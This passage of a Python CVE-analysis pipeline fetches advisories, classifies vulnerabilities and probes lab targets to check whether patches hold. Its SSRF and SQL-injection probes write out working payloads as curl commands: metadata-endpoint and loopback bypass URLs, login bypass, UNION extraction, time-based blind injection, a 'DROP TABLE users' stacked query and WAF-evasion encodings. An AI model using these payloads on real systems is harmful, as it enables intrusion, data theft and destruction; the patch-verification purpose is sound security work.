                    log.debug("[Stage 1] REST API failed (%s), falling back to HTML scraper", api_exc)
                    url = f"https://github.com/advisories/{ghsa_id}"
                    raw = _extractor.parse_github_advisory(url)
            else:
                # No token — use HTML scraper (works for public advisories)
                url = f"https://github.com/advisories/{ghsa_id}"
                raw = _extractor.parse_github_advisory(url)

        elif _extractor and re.match(r"CVE-", cve_or_ghsa_id, re.I):
            # Map CVE → GHSA via GraphQL, then fetch via REST API or HTML scraper
            ghsa_id = _resolve_ghsa_from_cve(cve_or_ghsa_id)
            if ghsa_id:
                if gh_token:
                    try:
                        raw = _extractor.fetch_global_advisory(ghsa_id, token=gh_token)
                        log.info("[Stage 1] Advisory fetched via GitHub REST API (CVE→GHSA)")
                    except Exception as api_exc:
                        log.debug("[Stage 1] REST API failed (%s), falling back to HTML", api_exc)
                        url = f"https://github.com/advisories/{ghsa_id}"
                        raw = _extractor.parse_github_advisory(url)
                else:
                    url = f"https://github.com/advisories/{ghsa_id}"
                    raw = _extractor.parse_github_advisory(url)
            else:
                # No GHSA mapping — fall back to NVD
                nvd_url = (f"https://services.nvd.nist.gov/rest/json/cves/2.0"
                           f"?cveId={cve_or_ghsa_id}")
                raw = _extractor.parse_nvd_json(nvd_url)
        else:
            # Bare HTTP fallback — query NVD directly
            raw = _nvd_fallback(cve_or_ghsa_id)

        advisory = raw if _extractor else _nvd_fallback(cve_or_ghsa_id)
        _api_meta = advisory.get("_api", {})
        result = {
            "ghsa_id":           advisory.get("advisory", {}).get("ghsa_id"),
            "cve_id":            advisory.get("advisory", {}).get("cve_id") or cve_id,
            "package_name":      advisory.get("package",  {}).get("name"),
            "ecosystem":         advisory.get("package",  {}).get("ecosystem"),
            "severity":          advisory.get("advisory", {}).get("severity"),
            "cvss_score":        advisory.get("advisory", {}).get("cvss_score"),
            "affected_versions": advisory.get("versions", {}).get("affected", []),
            "patched_versions":  advisory.get("versions", {}).get("patched",  []),
            "file_locations":    advisory.get("vulnerability", {}).get("file_locations", []),
            "root_cause":        advisory.get("vulnerability", {}).get("root_cause"),
            "references":        advisory.get("remediation", {}).get("references", []),
            "raw_description":   advisory.get("raw_description"),
            # REST API extras — present when fetched via GitHub REST, empty otherwise
            "cwe_ids":           _api_meta.get("cwe_ids", []),
            "cvss_v3_vector":    (_api_meta.get("cvss_v3") or {}).get("vector_string"),
            "cvss_v4_vector":    (_api_meta.get("cvss_v4") or {}).get("vector_string"),
            "advisory_state":    _api_meta.get("state"),
            "published_at":      _api_meta.get("published_at"),
        }
        log.info("[Stage 1] Advisory fetched — pkg=%s  severity=%s",
                 result.get("package_name"), result.get("severity"))
    except Exception as exc:
        deps.record_error(stage, exc)
        result = {"cve_id": cve_id, "_error": str(exc)}

    if not deps.no_cache and "_error" not in result:
        deps.cache.put(cve_id, stage, result)
    deps.completed.append(stage)
    return result


_GHSA_FROM_CVE_QUERY = """
  query($cveId: String!) {
    securityAdvisories(identifier: {type: CVE, value: $cveId}, first: 1) {
      nodes { ghsaId }
    }
  }
"""


def _resolve_ghsa_from_cve(cve_id: str) -> str | None:
    """Ask the GitHub Advisory GraphQL API to map a CVE ID to its GHSA ID.
    cve_id is passed as a GraphQL variable, not interpolated into the
    query text - this request carries GITHUB_TOKEN, and cve_id can
    originate from an external feed entry, so it is not trusted input."""
    token = os.environ.get("GITHUB_TOKEN", "")
    try:
        resp = requests.post(
            "https://api.github.com/graphql",
            json={"query": _GHSA_FROM_CVE_QUERY, "variables": {"cveId": cve_id}},
            headers={
                "Authorization": f"Bearer {token}" if token else "",
                "User-Agent": "cve-pipeline/1.0",
            },
            timeout=10,
        )
        nodes = resp.json().get("data", {}).get("securityAdvisories", {}).get("nodes", [])
        return nodes[0]["ghsaId"] if nodes else None
    except Exception:
        return None


def _nvd_fallback(cve_id: str) -> dict:
    url = f"https://services.nvd.nist.gov/rest/json/cves/2.0?cveId={cve_id}"
    resp = requests.get(url, headers={"User-Agent": "cve-pipeline/1.0"}, timeout=15)
    resp.raise_for_status()
    vulns = resp.json().get("vulnerabilities", [])
    if not vulns:
        return {"advisory": {}, "package": {}, "versions": {}, "vulnerability": {},
                "remediation": {}, "raw_description": ""}
    cve = vulns[0].get("cve", {})
    descs = cve.get("descriptions", [])
    desc = next((d["value"] for d in descs if d.get("lang") == "en"), "")
    metrics = cve.get("metrics", {})
    score, sev = None, None
    for key in ["cvssMetricV31", "cvssMetricV30", "cvssMetricV2"]:
        if key in metrics and metrics[key]:
            m = metrics[key][0]
            score = m.get("cvssData", {}).get("baseScore")
            sev   = m.get("cvssData", {}).get("baseSeverity") or m.get("baseSeverity")
            break
    refs = [r["url"] for r in cve.get("references", []) if "url" in r]
    # NVD's own structured CWE field - a real classification signal that
    # existed all along and was simply never read. Real-world example this
    # caught: CVE-2026-42208's NVD prose says a query "mixed the caller-
    # supplied key value into the query text instead of passing it as a
    # separate parameter" - correct SQLi (CWE-89), but the words "SQL" and
    # "injection" never appear, so _classify_from_text's keyword matching
    # alone landed on UNKNOWN despite NVD already knowing the exact CWE.
    cwe_ids = [w["value"] for weak in cve.get("weaknesses", [])
               for w in weak.get("description", [])
               if w.get("lang") == "en" and w.get("value", "").startswith("CWE-")]
    return {
        "advisory": {"cve_id": cve.get("id"), "severity": sev, "cvss_score": score},
        "package":  {},
        "versions": {},
        "vulnerability": {"root_cause": desc[:600] if desc else None},
        "remediation": {"references": refs[:10]},
        "raw_description": desc[:1500],
        "_api": {"cwe_ids": cwe_ids},
    }


# ─────────────────────────────────────────────────────────────────────────────
# Tool 2 — Vulnerability analysis
# ─────────────────────────────────────────────────────────────────────────────


def analyze_vulnerability(
    ctx: RunContext[PipelineDeps],
    advisory_json: str,
) -> dict:
    """
    Classify the vulnerability, identify unsafe code patterns, and describe
    the fix (if diff auditor is available). Returns a VulnAnalysisResult dict.
    """
    deps  = ctx.deps
    stage = "2_analysis"
    cve_id = deps.cve_id

    if not deps.no_cache:
        cached = deps.cache.get(cve_id, stage)
        if cached:
            deps.completed.append(stage)
            return cached

    log.info("[Stage 2] Analysing vulnerability patterns …")
    result: dict = {}

    try:
        advisory: dict = json.loads(advisory_json) if isinstance(advisory_json, str) else advisory_json

        if _auditor:
            # Try to fetch real before/after code from GitHub commit references.
            # This makes the diff auditor work for ANY CVE, not just the
            # hardcoded lmdeploy SSRF example.
            references = advisory.get("references", [])
            code_diff = _fetch_github_code_diff(references)

            if code_diff:
                src_a, src_b, filename = code_diff
                label_a = f"vulnerable ({filename})"
                label_b = f"patched    ({filename})"
            else:
                # No commit link found — fall back to advisory text classification
                vuln_class = _infer_vuln_class(advisory)
                if "ssrf" in vuln_class.lower() and hasattr(_auditor, "VERSION_A"):
                    # Last resort: use the embedded lmdeploy demo only for SSRF
                    src_a, src_b = _auditor.VERSION_A, _auditor.VERSION_B
                    label_a, label_b = "vulnerable (pre-patch)", "patched"
                else:
                    src_a, src_b = "", ""
                    label_a, label_b = "version_a", "version_b"

            report = _auditor.build_report(
                label_a=label_a, label_b=label_b,
                src_a=src_a, src_b=src_b,
            )
            result = {
                "vulnerability_class": report.vulnerability_class,
                "cwe":                 report.cwe,
                "confidence":          report.confidence,
                "unsafe_patterns":     report.unsafe_patterns,
                "changed_functions":   report.changed_functions,
                "fix_summary":         report.fix_description.get("summary") or "",
                "trigger_conditions":  report.trigger_conditions,
                "diff_summary":        report.diff_summary,
            }
        else:
            # Lightweight fallback: prefer the advisory's own structured CWE
            # field (see _classify_from_cwe) over prose keyword matching -
            # real NVD advisories routinely describe a bug's mechanism
            # ("mixed the caller-supplied value into the query text")
            # without ever using the words a keyword scan looks for.
            desc = advisory.get("raw_description", "") or ""
            cwe_hit = _classify_from_cwe(advisory.get("cwe_ids") or [])
            vuln_class, cwe = cwe_hit if cwe_hit else _classify_from_text(desc)
            result = {
                "vulnerability_class": vuln_class,
                "cwe":                 cwe,
                "confidence":          "MEDIUM",
                "unsafe_patterns":     [],
                "changed_functions":   [],
                "fix_summary":         advisory.get("root_cause") or "",
                "trigger_conditions":  _trigger_from_class(vuln_class),
                "diff_summary":        {},
            }

        log.info("[Stage 2] Class=%s  CWE=%s  confidence=%s",
                 result["vulnerability_class"], result["cwe"], result["confidence"])
    except Exception as exc:
        deps.record_error(stage, exc)
        result = {"vulnerability_class": "UNKNOWN", "cwe": "N/A",
                  "confidence": "LOW", "_error": str(exc)}

    if not deps.no_cache and "_error" not in result:
        deps.cache.put(cve_id, stage, result)
    deps.completed.append(stage)
    return result


def _fetch_github_code_diff(references: list[str]) -> tuple[str, str, str] | None:
    """
    Resolve any GitHub reference URL to a commit SHA, then download the
    before/after versions of the most relevant changed file.

    Handles all reference types found in GHSA and NVD advisories:
      - /commit/SHA           direct commit link
      - /pull/NUM             PR → merge_commit_sha via GitHub API
      - /compare/TAG1...TAG2  compare view → head commit of the range
      - /releases/tag/TAG     release tag → tag's commit SHA

    Returns (code_before, code_after, filename) or None if not found.
    """
    _GH_RE = {
        "commit":  re.compile(r"github\.com/([^/\s]+/[^/\s]+)/commit/([a-f0-9]{7,40})", re.I),
        "pull":    re.compile(r"github\.com/([^/\s]+/[^/\s]+)/pull/(\d+)", re.I),
        "compare": re.compile(r"github\.com/([^/\s]+/[^/\s]+)/compare/([^#\s]+)", re.I),
        "release": re.compile(r"github\.com/([^/\s]+/[^/\s]+)/releases/tag/([^#\s/]+)", re.I),
    }

    headers: dict = {
        "Accept":     "application/vnd.github+json",
        "User-Agent": "cve-pipeline/1.0",
    }
    token = os.environ.get("GITHUB_TOKEN", "")
    if token:
        headers["Authorization"] = f"Bearer {token}"

    def _gh_get(url: str) -> dict:
        r = requests.get(url, headers=headers, timeout=12)
        r.raise_for_status()
        return r.json()

    def _resolve_to_sha(ref: str) -> tuple[str, str] | None:
        """Return (repo, sha) for a GitHub reference URL, or None."""
        # 1. Direct commit
        m = _GH_RE["commit"].search(ref)
        if m:
            return m.group(1), m.group(2)

        # 2. Pull request → merge commit
        m = _GH_RE["pull"].search(ref)
        if m:
            repo, pr_num = m.group(1), m.group(2)
            try:
                pr = _gh_get(f"https://api.github.com/repos/{repo}/pulls/{pr_num}")
                sha = pr.get("merge_commit_sha") or pr.get("head", {}).get("sha")
                if sha:
                    return repo, sha
            except Exception as e:
                log.debug("PR resolve failed %s#%s: %s", repo, pr_num, e)
            return None

        # 3. Compare view (e.g. v1.0...v1.1) → head commit of range
        m = _GH_RE["compare"].search(ref)
        if m:
            repo, compare = m.group(1), m.group(2)
            try:
                data = _gh_get(f"https://api.github.com/repos/{repo}/compare/{compare}")
                sha = data.get("head_commit", {}).get("sha") or \
                      data.get("commits", [{}])[-1].get("sha")
                if sha:
                    return repo, sha
            except Exception as e:
                log.debug("Compare resolve failed %s %s: %s", repo, compare, e)
            return None

        # 4. Release tag → commit SHA
        m = _GH_RE["release"].search(ref)
        if m:
            repo, tag = m.group(1), m.group(2)
            try:
                tag_data = _gh_get(f"https://api.github.com/repos/{repo}/git/ref/tags/{tag}")
                obj = tag_data.get("object", {})
                sha = obj.get("sha", "")
                # Annotated tags point to a tag object, not a commit directly
                if obj.get("type") == "tag":
                    tag_obj = _gh_get(f"https://api.github.com/repos/{repo}/git/tags/{sha}")
                    sha = tag_obj.get("object", {}).get("sha", sha)
                if sha:
                    return repo, sha
            except Exception as e:
                log.debug("Release tag resolve failed %s %s: %s", repo, tag, e)
            return None

        return None

    def _download_file_versions(repo: str, sha: str) -> tuple[str, str, str] | None:
        """Fetch before/after versions of the most relevant file in a commit."""
        try:
            commit_data = _gh_get(f"https://api.github.com/repos/{repo}/commits/{sha}")
        except Exception as e:
            log.debug("Commit detail fetch failed %s@%s: %s", repo, sha[:8], e)
            return None

        changed = commit_data.get("files", [])
        # Prefer source files over config/docs; within source, prefer Python
        _SRC_EXT = (".py", ".js", ".ts", ".java", ".go", ".rb", ".php",
                    ".c", ".cpp", ".rs", ".cs")
        src = [f for f in changed if f.get("filename", "").endswith(_SRC_EXT)]
        py  = [f for f in src if f.get("filename", "").endswith(".py")]
        target = (py or src or changed)[:1]
        if not target:
            return None

        filename = target[0]["filename"]
        parents  = commit_data.get("parents", [])
        parent_sha = parents[0]["sha"] if parents else None
        raw_base = f"https://raw.githubusercontent.com/{repo}"

        code_before, code_after = "", ""
        try:
            if parent_sha:
                r = requests.get(f"{raw_base}/{parent_sha}/{filename}", timeout=12)
                if r.status_code == 200:
                    code_before = r.text
            r = requests.get(f"{raw_base}/{sha}/{filename}", timeout=12)
            if r.status_code == 200:
                code_after = r.text
        except Exception as e:
            log.debug("Raw file download failed: %s", e)

        if code_before or code_after:
            return code_before, code_after, filename
        return None

    # ── Walk references in priority order: commit > PR > compare > release ──
    priority = ["commit", "pull", "compare", "release"]
    buckets: dict[str, list[str]] = {k: [] for k in priority}
    for ref in references:
        for kind in priority:
            if _GH_RE[kind].search(ref):
                buckets[kind].append(ref)
                break

    for kind in priority:
        for ref in buckets[kind]:
            resolved = _resolve_to_sha(ref)
            if not resolved:
                continue
            repo, sha = resolved
            result = _download_file_versions(repo, sha)
            if result:
                code_before, code_after, filename = result
                log.info("[Stage 2] Fetched real code diff from %s @ %s (%s) via %s ref",
                         repo, sha[:8], filename, kind)
                return code_before, code_after, filename

    log.info("[Stage 2] No GitHub code diff found in references — using text classification")
    return None


_CWE_TO_CLASS: dict[str, tuple[str, str]] = {
    "CWE-918": ("Server-Side Request Forgery (SSRF)", "CWE-918"),
    "CWE-89":  ("SQL Injection", "CWE-89"),
    "CWE-78":  ("OS Command Injection", "CWE-78"),
    "CWE-77":  ("OS Command Injection", "CWE-77"),
    "CWE-79":  ("Cross-Site Scripting (XSS)", "CWE-79"),
    "CWE-80":  ("Cross-Site Scripting (XSS)", "CWE-80"),
    "CWE-87":  ("Cross-Site Scripting (XSS)", "CWE-87"),
    "CWE-22":  ("Path Traversal", "CWE-22"),
    "CWE-23":  ("Path Traversal", "CWE-23"),
    "CWE-502": ("Insecure Deserialization", "CWE-502"),
    "CWE-611": ("XML External Entity (XXE) Injection", "CWE-611"),
    "CWE-121": ("Buffer Overflow", "CWE-121"),
    "CWE-122": ("Buffer Overflow", "CWE-122"),
    "CWE-416": ("Use After Free", "CWE-416"),
    "CWE-191": ("Integer Underflow", "CWE-191"),
    "CWE-190": ("Integer Overflow", "CWE-190"),
}


def _classify_from_cwe(cwe_ids: list[str]) -> tuple[str, str] | None:
    """Prefer the advisory's own structured CWE field over prose keyword
    matching when one is available - see the "_api.cwe_ids" plumbing added
    to ghsa_extractor.py's parse_nvd_json / cve_pipeline.py's _nvd_fallback.
    A real CWE ID beats guessing from free text every time text doesn't
    happen to use the exact vocabulary this file's regexes look for."""
    for cwe in cwe_ids:
        hit = _CWE_TO_CLASS.get(cwe.upper())
        if hit:
            return hit
    return None


def _infer_vuln_class(advisory: dict) -> str:
    text = (advisory.get("raw_description") or "").lower()
    if "ssrf" in text or "server-side request forgery" in text:
        return "Server-Side Request Forgery (SSRF)"
    if "sql injection" in text or "sqli" in text:
        return "SQL Injection"
    if "command injection" in text or "os command" in text:
        return "OS Command Injection"
    if "path traversal" in text or "directory traversal" in text:
        return "Path Traversal"
    if "xss" in text or "cross-site scripting" in text:
        return "Cross-Site Scripting (XSS)"
    if "deserialization" in text or "pickle" in text:
        return "Insecure Deserialization"
    return "UNKNOWN"


def _classify_from_text(text: str) -> tuple[str, str]:
    t = text.lower()
    checks = [
        ("ssrf", "Server-Side Request Forgery (SSRF)", "CWE-918"),
        ("server-side request forgery", "Server-Side Request Forgery (SSRF)", "CWE-918"),
        ("sql injection", "SQL Injection", "CWE-89"),
        ("os command", "OS Command Injection", "CWE-78"),
        ("command injection", "OS Command Injection", "CWE-78"),
        ("path traversal", "Path Traversal", "CWE-22"),
        ("directory traversal", "Path Traversal", "CWE-22"),
        ("cross-site scripting", "Cross-Site Scripting (XSS)", "CWE-79"),
        ("deserialization", "Insecure Deserialization", "CWE-502"),
        ("xxe", "XML External Entity (XXE) Injection", "CWE-611"),
        ("race condition", "Race Condition", "CWE-362"),
        ("use-after-free", "Use After Free", "CWE-416"),
        ("buffer overflow", "Buffer Overflow", "CWE-121"),
    ]
    for kw, name, cwe in checks:
        if kw in t:
            return name, cwe
    return "UNKNOWN", "N/A"


def _trigger_from_class(vuln_class: str) -> str:
    mapping = {
        "Server-Side Request Forgery":
            "Attacker supplies a user-controlled URL pointing to an internal address "
            "(e.g. 169.254.169.254) which the server fetches without IP validation.",
        "SQL Injection":
            "Attacker injects SQL metacharacters into user-controlled input that is "
            "concatenated directly into a SQL query string.",
        "OS Command Injection":
            "Attacker injects shell metacharacters (;, |, $()) into input passed to "
            "os.system() or subprocess with shell=True.",
        "Path Traversal":
            "Attacker supplies '../' sequences in a filename parameter to escape the "
            "intended directory and read or write arbitrary files.",
    }
    for key, desc in mapping.items():
        if key.lower() in vuln_class.lower():
            return desc
    return "Refer to the advisory description for trigger conditions."


# ─────────────────────────────────────────────────────────────────────────────
# Tool 3 — Generic vulnerability probe (dispatches by vuln class)
# ─────────────────────────────────────────────────────────────────────────────

def run_vuln_probe(
    ctx: RunContext[PipelineDeps],
    vulnerability_class: str,
    code_before: str = "",
    code_after:  str = "",
) -> dict:
    """
    Run the appropriate probe for the detected vulnerability class.

    Dispatches to:
      SSRF              → live callback probe against the lab server
      SQL Injection     → payload injection test against parameterised vs raw query
      OS Command Inject → static + runtime shell-escape test
      Path Traversal    → sandbox escape test using a temp directory
      XSS               → unescaped output detection in rendered HTML
      Deserialization   → unsafe pickle/yaml.load pattern detection
      Others            → static code pattern analysis + PoC payload generation

    Returns a ProbeResult-shaped dict with:
      ran, probe_type, vulnerable_verdict, patched_verdict,
      confirmed, poc_payload, detail, elapsed_s
    """
    deps   = ctx.deps
    stage  = "3_vuln_probe"
    cve_id = deps.cve_id

    if not deps.no_cache:
        cached = deps.cache.get(cve_id, stage)
        if cached:
            deps.completed.append(stage)
            return cached

    if deps.skip_probe:
        result = {"ran": False, "skip_reason": "--no-probe flag set",
                  "probe_type": "skipped"}
        deps.completed.append(stage)
        return result

    t0    = time.monotonic()
    vc    = vulnerability_class.lower()
    result: dict = {}

    log.info("[Stage 3] Running %s probe …", vulnerability_class)

    # ── SSRF ─────────────────────────────────────────────────────────────────
    if "ssrf" in vc or "server-side request forgery" in vc:
        result = _probe_ssrf(deps)

    # ── SQL Injection ─────────────────────────────────────────────────────────
    elif "sql" in vc:
        result = _probe_sqli(code_before, code_after)

    # ── OS Command Injection ──────────────────────────────────────────────────
    elif "command" in vc or "os command" in vc:
        result = _probe_cmdi(code_before, code_after)

    # ── Path Traversal ────────────────────────────────────────────────────────
    elif "path traversal" in vc or "directory traversal" in vc:
        result = _probe_path_traversal(code_before, code_after)

    # ── XSS ──────────────────────────────────────────────────────────────────
    elif "xss" in vc or "cross-site scripting" in vc:
        result = _probe_xss(code_before, code_after)

    # ── Insecure Deserialization ──────────────────────────────────────────────
    elif "deserializ" in vc or "pickle" in vc:
        result = _probe_deserialization(code_before, code_after)

    # ── Memory-safety (buffer overflow / UAF / underflow, native C/C++) ──────
    elif any(k in vc for k in ("buffer overflow", "use after free", "use-after-free",
                                "underflow", "overflow", "cwe-121", "cwe-416", "cwe-191")):
        result = _probe_memory_safety(code_before, code_after)

    # ── Fallback: static pattern analysis ────────────────────────────────────
    else:
        result = _probe_static_generic(vulnerability_class, code_before, code_after)

    result["probe_type"]     = vulnerability_class
    result["elapsed_s"]      = round(time.monotonic() - t0, 2)
    result.setdefault("ran", True)
    result.setdefault("curl_commands",  [])
    result.setdefault("bypass_results", [])

    log.info("[Stage 3] probe_type=%s  confirmed=%s  elapsed=%.1fs",
             vulnerability_class, result.get("confirmed"), result["elapsed_s"])

    if not deps.no_cache and "_error" not in result:
        deps.cache.put(cve_id, stage, result)
    deps.completed.append(stage)
    return result


# ── probe implementations ─────────────────────────────────────────────────────

def _probe_ssrf(deps: "PipelineDeps") -> dict:
    """
    Live SSRF probe + bypass tests against the lab server.
    Tests vulnerable and patched modes, then tries real bypass techniques
    against patched to confirm whether the patch is bypass-resistant.
    """
    lab_url = deps.lab_url

    curl_base = [
        f'# Basic SSRF test — internal metadata',
        f'curl -s -X POST "{lab_url}/fetch" \\',
        f'  -H "Content-Type: application/json" \\',
        f'  -d \'{{"url":"http://169.254.169.254/latest/meta-data/"}}\'',
        f'',
        f'# Switch to vulnerable mode first',
        f'curl -s -X PUT "{lab_url}/mode" \\',
        f'  -H "Content-Type: application/json" -d \'{{"mode":"vulnerable"}}\'',
        f'',
        f'# Switch to patched mode',
        f'curl -s -X PUT "{lab_url}/mode" \\',
        f'  -H "Content-Type: application/json" -d \'{{"mode":"patched"}}\'',
        f'',
        f'# Switch to hardened mode',
        f'curl -s -X PUT "{lab_url}/mode" \\',
        f'  -H "Content-Type: application/json" -d \'{{"mode":"hardened"}}\'',
    ]

    if _probe is None:
        return {
            "ran": False,
            "skip_reason": "ssrf_lab not importable",
            "curl_commands": curl_base,
            "bypass_results": _theoretical_ssrf_bypasses(lab_url),
        }

    try:
        lab = LabClient(lab_url)
        if not lab.ping():
            return {
                "ran": False,
                "skip_reason": f"Lab server not reachable at {lab_url}",
                "curl_commands": curl_base,
                "bypass_results": _theoretical_ssrf_bypasses(lab_url),
            }

        with CallbackServer() as cb:
            port = cb.port
            vuln_r    = probe_mode(lab, "vulnerable", cb, wait_s=4.0)
            patched_r = probe_mode(lab, "patched",    cb, wait_s=4.0)
            bypass_rs = _live_ssrf_bypasses(lab_url, port)

        curl_commands = curl_base + [
            f'',
            f'# Redirect bypass attempt against patched',
            f'curl -s -X POST "{lab_url}/fetch" \\',
            f'  -H "Content-Type: application/json" \\',
            f'  -d \'{{"url":"https://httpbin.org/redirect-to?url=http://127.0.0.1:{port}/redirect-probe&status_code=302"}}\'',
            f'',
            f'# IPv6 loopback bypass',
            f'curl -s -X POST "{lab_url}/fetch" \\',
            f'  -H "Content-Type: application/json" \\',
            f'  -d \'{{"url":"http://[::1]:{port}/ipv6-probe"}}\'',
            f'',
            f'# Decimal IP bypass (127.0.0.1 = 2130706433)',
            f'curl -s -X POST "{lab_url}/fetch" \\',
            f'  -H "Content-Type: application/json" \\',
            f'  -d \'{{"url":"http://2130706433:{port}/decimal-probe"}}\'',
        ]

        return {
            "ran":                True,
            "vulnerable_verdict": vuln_r.verdict,
            "patched_verdict":    patched_r.verdict,
            "vulnerable_detail":  vuln_r.verdict_reason,
            "patched_detail":     patched_r.verdict_reason,
            "confirmed":          vuln_r.ssrf_confirmed,
            "poc_payload":        f"http://169.254.169.254/latest/meta-data/ → callback:{port}",
            "detail":             f"vulnerable={vuln_r.verdict}  patched={patched_r.verdict}",
            "curl_commands":      curl_commands,
            "bypass_results":     bypass_rs,
        }
    except Exception as exc:
        return {
            "ran": False, "skip_reason": str(exc), "_error": str(exc),
            "curl_commands": curl_base,
            "bypass_results": _theoretical_ssrf_bypasses(lab_url),
        }


def _live_ssrf_bypasses(lab_url: str, callback_port: int) -> list[dict]:
    """
    Test real SSRF bypass techniques against the PATCHED lab server.
    Switches lab to patched mode, fires each bypass URL, records verdict.
    """
    results = []

    # Switch to patched mode
    try:
        requests.put(f"{lab_url}/mode", json={"mode": "patched"}, timeout=5)
    except Exception:
        pass

    bypasses = [
        {
            "name":      "HTTP Redirect (TOCTOU)",
            "technique": "Public redirector → 302 → private callback. Bypasses IP check because validation happens before redirect is followed.",
            "url":       f"https://httpbin.org/redirect-to?url=http://127.0.0.1:{callback_port}/redirect-probe&status_code=302",
            "curl":      f'curl -s -X POST "{lab_url}/fetch" -H "Content-Type: application/json" -d \'{{"url":"https://httpbin.org/redirect-to?url=http://127.0.0.1:{callback_port}/redirect-probe&status_code=302"}}\'',
        },
        {
            "name":      "IPv6 Loopback",
            "technique": "Use [::1] instead of 127.0.0.1. Some blocklists only check IPv4.",
            "url":       f"http://[::1]:{callback_port}/ipv6-probe",
            "curl":      f'curl -s -X POST "{lab_url}/fetch" -H "Content-Type: application/json" -d \'{{"url":"http://[::1]:{callback_port}/ipv6-probe"}}\'',
        },
        {
            "name":      "Decimal IP",
            "technique": "127.0.0.1 expressed as integer 2130706433. Parsed by OS, bypasses string-based blocklist.",
            "url":       f"http://2130706433:{callback_port}/decimal-probe",
            "curl":      f'curl -s -X POST "{lab_url}/fetch" -H "Content-Type: application/json" -d \'{{"url":"http://2130706433:{callback_port}/decimal-probe"}}\'',
        },
        {
            "name":      "Short IP (127.1)",
            "technique": "Abbreviated loopback — resolves to 127.0.0.1 on most OS network stacks.",
            "url":       f"http://127.1:{callback_port}/shortip-probe",
            "curl":      f'curl -s -X POST "{lab_url}/fetch" -H "Content-Type: application/json" -d \'{{"url":"http://127.1:{callback_port}/shortip-probe"}}\'',
        },
        {
            "name":      "URL-Encoded IP",
            "technique": "Percent-encode the dots: 127%2E0%2E0%2E1. Decoded by HTTP client, bypasses string match.",
            "url":       f"http://127%2E0%2E0%2E1:{callback_port}/encoded-probe",
            "curl":      f'curl -s -X POST "{lab_url}/fetch" -H "Content-Type: application/json" -d \'{{"url":"http://127%2E0%2E0%2E1:{callback_port}/encoded-probe"}}\'',
        },
    ]

    with CallbackServer() as cb2:
        for b in bypasses:
            verdict = "THEORETICAL"
            blocked = None
            hit     = False
            try:
                resp = requests.post(
                    f"{lab_url}/fetch",
                    json={"url": b["url"]},
                    timeout=6,
                )
                blocked = (resp.status_code == 422)
                hit     = getattr(cb2, "hits", 0) > 0
                if blocked:
                    verdict = "✓ BLOCKED (live)"
                elif hit:
                    verdict = "✗ EXPLOITED (live — bypass confirmed!)"
                else:
                    verdict = f"? INCONCLUSIVE (status={resp.status_code})"
            except Exception as e:
                verdict = f"ERROR: {e}"

            results.append({
                "name":      b["name"],
                "technique": b["technique"],
                "url":       b["url"],
                "curl":      b["curl"],
                "verdict":   verdict,
                "blocked":   blocked,
                "hit":       hit,
                "tested":    True,
            })
            log.info("  [bypass] %-30s → %s", b["name"], verdict)

    return results


def _theoretical_ssrf_bypasses(lab_url: str) -> list[dict]:
    """Return theoretical bypass entries (no live test — lab not reachable)."""
    return [
        {"name": "HTTP Redirect (TOCTOU)",
         "technique": "Public redirector → 302 → private IP. Bypasses pre-fetch IP check.",
         "curl": f'curl -s -X POST "{lab_url}/fetch" -H "Content-Type: application/json" -d \'{{"url":"https://httpbin.org/redirect-to?url=http://169.254.169.254/&status_code=302"}}\'',
         "verdict": "THEORETICAL (lab offline)", "tested": False},
        {"name": "IPv6 Loopback",
         "technique": "Use [::1] — bypasses IPv4-only blocklists.",
         "curl": f'curl -s -X POST "{lab_url}/fetch" -H "Content-Type: application/json" -d \'{{"url":"http://[::1]/probe"}}\'',
         "verdict": "THEORETICAL (lab offline)", "tested": False},
        {"name": "Decimal IP (2130706433)",
         "technique": "127.0.0.1 as integer — OS resolves it, string checks miss it.",
         "curl": f'curl -s -X POST "{lab_url}/fetch" -H "Content-Type: application/json" -d \'{{"url":"http://2130706433/probe"}}\'',
         "verdict": "THEORETICAL (lab offline)", "tested": False},
        {"name": "DNS Rebinding",
         "technique": "Domain resolves to public IP on check, rebinds to 127.0.0.1 on fetch.",
         "curl": f'curl -s -X POST "{lab_url}/fetch" -H "Content-Type: application/json" -d \'{{"url":"http://your-rebind-domain.com/probe"}}\'',
         "verdict": "THEORETICAL (lab offline)", "tested": False},
    ]


def _probe_sqli(code_before: str, code_after: str) -> dict:
    """Detect SQLi — string-concat vs parameterised queries."""
    import re
    unsafe_patterns = [
        r'["\'].*\+.*\bWHERE\b',
        r'f["\'].*SELECT.*\{',
        r'%\s*\(.*\)\s*["\']',
        r'\.format\s*\(',
        r'cursor\.execute\s*\(\s*["\'].*\+',
    ]
    safe_patterns = [
        r'cursor\.execute\s*\(\s*["\'].*\?',
        r'cursor\.execute\s*\(\s*["\'].*%s',
        r'cursor\.execute\s*\(\s*["\'].*\$\d',
        r'sqlalchemy.*bindparam',
        r'prepare\s*\(',
    ]

    vuln_hits   = [p for p in unsafe_patterns if re.search(p, code_before, re.I | re.S)]
    patched_ok  = any(re.search(p, code_after, re.I | re.S) for p in safe_patterns)
    vuln_absent = not any(re.search(p, code_after, re.I | re.S) for p in unsafe_patterns)
    confirmed   = bool(vuln_hits) and (patched_ok or vuln_absent)
    poc         = ("' OR '1'='1' --" if vuln_hits else "No injectable pattern found")

    curl_commands = [
        "# Basic authentication bypass",
        "curl -s -X POST 'http://target/login' \\",
        "  -d \"username=' OR '1'='1' --&password=x\"",
        "",
        "# Union-based data extraction",
        "curl -s -G 'http://target/search' \\",
        "  --data-urlencode \"q=' UNION SELECT table_name,2,3 FROM information_schema.tables--\"",
        "",
        "# Time-based blind SQLi (confirm injectable)",
        "curl -s -G 'http://target/search' \\",
        "  --data-urlencode \"q=' AND SLEEP(5)--\"",
        "",
        "# Stacked queries (PostgreSQL/MSSQL)",
        "curl -s -G 'http://target/item' \\",
        "  --data-urlencode \"id=1; DROP TABLE users--\"",
    ]

    bypass_results = [
        {
            "name":      "Comment Stripping Bypass",
            "technique": "Inline /**/ comments between keywords evade simple regex filters.",
            "payload":   "' OR/**/1=1--",
            "curl":      "curl -s -G 'http://target/search' --data-urlencode \"q=' OR/**/1=1--\"",
            "verdict":   "THEORETICAL — test against WAF/patched endpoint",
            "tested":    False,
        },
        {
            "name":      "Case Variation",
            "technique": "Mixed case bypasses case-sensitive keyword filters.",
            "payload":   "' oR '1'='1",
            "curl":      "curl -s -G 'http://target/search' --data-urlencode \"q=' oR '1'='1\"",
            "verdict":   "THEORETICAL",
            "tested":    False,
        },
        {
            "name":      "URL Double-Encoding",
            "technique": "Double-encode quotes/spaces — WAF decodes once, app decodes twice.",
            "payload":   "%2527%20OR%25201%253D1--",
            "curl":      "curl -s 'http://target/search?q=%2527%20OR%25201%253D1--'",
